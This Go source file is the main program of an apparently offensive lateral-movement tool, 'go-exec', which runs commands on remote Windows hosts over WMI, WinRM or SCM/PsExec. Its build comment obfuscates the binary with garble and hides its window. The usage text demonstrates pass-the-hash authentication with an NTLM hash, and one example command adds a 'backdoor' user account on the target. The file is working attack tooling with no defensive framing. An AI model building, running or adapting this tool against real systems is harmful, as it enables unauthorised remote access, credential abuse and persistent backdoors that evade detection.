//go:build windows

// go-exec — Remote command execution over WMI, WinRM, or SCM/PsExec.
//
// Build (cross-compile from Linux):
//
//	GOOS=windows GOARCH=amd64 CGO_ENABLED=0 \
//	  garble -seed=random -literals build -ldflags="-s -w -H windowsgui" \
//	  -o go-exec.exe ./cmd/go-exec/
package main

import (
	"flag"
	"fmt"
	"os"

	goexec "go-exec/internal/exec"
)

const usage = `go-exec — Remote command execution tool

Usage:
  go-exec.exe -method <method> -target <host> -cmd <command> [auth flags]

Methods:
  wmi     WMI Win32_Process.Create (DCOM, port 135)
  winrm   Windows Remote Management HTTP/S (port 5985/5986)
  psexec  SCM service-based execution over SMB (port 445)

Auth flags:
  -user   <user>    Username (DOMAIN\user or user@domain)
  -pass   <pass>    Password
  -hash   <hash>    NTLM hash for pass-the-hash (LM:NTLM or :NTLM)

Other flags:
  -target <host>    Target hostname or IP (required)
  -cmd    <cmd>     Command to execute on the target (required)
  -method <name>    Execution method (required)
  -port   <n>       Override default port
  -https            Use HTTPS for WinRM (port 5986)

Examples:
  # WMI with explicit creds:
  go-exec.exe -method wmi -target 192.168.1.10 -user CORP\jdoe -pass P@ssw0rd \
    -cmd "cmd.exe /c whoami > C:\Windows\Temp\out.txt"

  # WinRM with password:
  go-exec.exe -method winrm -target 192.168.1.10 -user jdoe -pass P@ssw0rd \
    -cmd "ipconfig /all"

  # WinRM with NTLM hash (pass-the-hash):
  go-exec.exe -method winrm -target 192.168.1.10 -user jdoe \
    -hash aad3b435b51404eeaad3b435b51404ee:8846f7eaee8fb117ad06bdd830b7586c \
    -cmd "whoami"

  # PsExec-style via SCM:
  go-exec.exe -method psexec -target 192.168.1.10 -user CORP\admin -pass P@ssw0rd \
    -cmd "net user backdoor P@ss123 /add"
`

func main() {
	fs := flag.NewFlagSet("go-exec", flag.ExitOnError)

	methodFlag := fs.String("method", "", "Execution method")
	targetFlag := fs.String("target", "", "Target host")
	cmdFlag    := fs.String("cmd",    "", "Command to execute")
	userFlag   := fs.String("user",   "", "Username")
	passFlag   := fs.String("pass",   "", "Password")
	hashFlag   := fs.String("hash",   "", "NTLM hash")
	portFlag   := fs.Int("port",      0,  "Override port")
	httpsFlag  := fs.Bool("https",    false, "HTTPS for WinRM")
	helpFlag   := fs.Bool("h",        false, "Show help")

	fs.Usage = func() { fmt.Fprint(os.Stderr, usage) }
	fs.Parse(os.Args[1:])

	if *helpFlag {
		fmt.Print(usage)
		return
	}
	if *methodFlag == "" || *targetFlag == "" || *cmdFlag == "" {
		fmt.Fprintln(os.Stderr, "error: -method, -target, and -cmd are required")
		os.Exit(1)
	}

	var method goexec.Method
	switch *methodFlag {
	case "wmi":
		method = goexec.MethodWMI
	case "winrm":
		method = goexec.MethodWinRM
	case "psexec":
		method = goexec.MethodPsExec
	default:
		fmt.Fprintf(os.Stderr, "unknown method %q (use: wmi|winrm|psexec)\n", *methodFlag)
		os.Exit(1)
	}

	opts := goexec.Options{
		Method:   method,
		Target:   *targetFlag,
		Username: *userFlag,
		Password: *passFlag,
		Hash:     *hashFlag,
		Command:  *cmdFlag,
		Port:     *portFlag,
		HTTPS:    *httpsFlag,
		Out:      os.Stdout,
	}

	var err error
	switch method {
	case goexec.MethodWMI:
		err = goexec.RunWMI(opts)
	case goexec.MethodWinRM:
		err = goexec.RunWinRM(opts)
	case goexec.MethodPsExec:
		err = goexec.RunPsExec(opts)
	}

	if err != nil {
		fmt.Fprintf(os.Stderr, "[-] %v\n", err)
		os.Exit(1)
	}
}
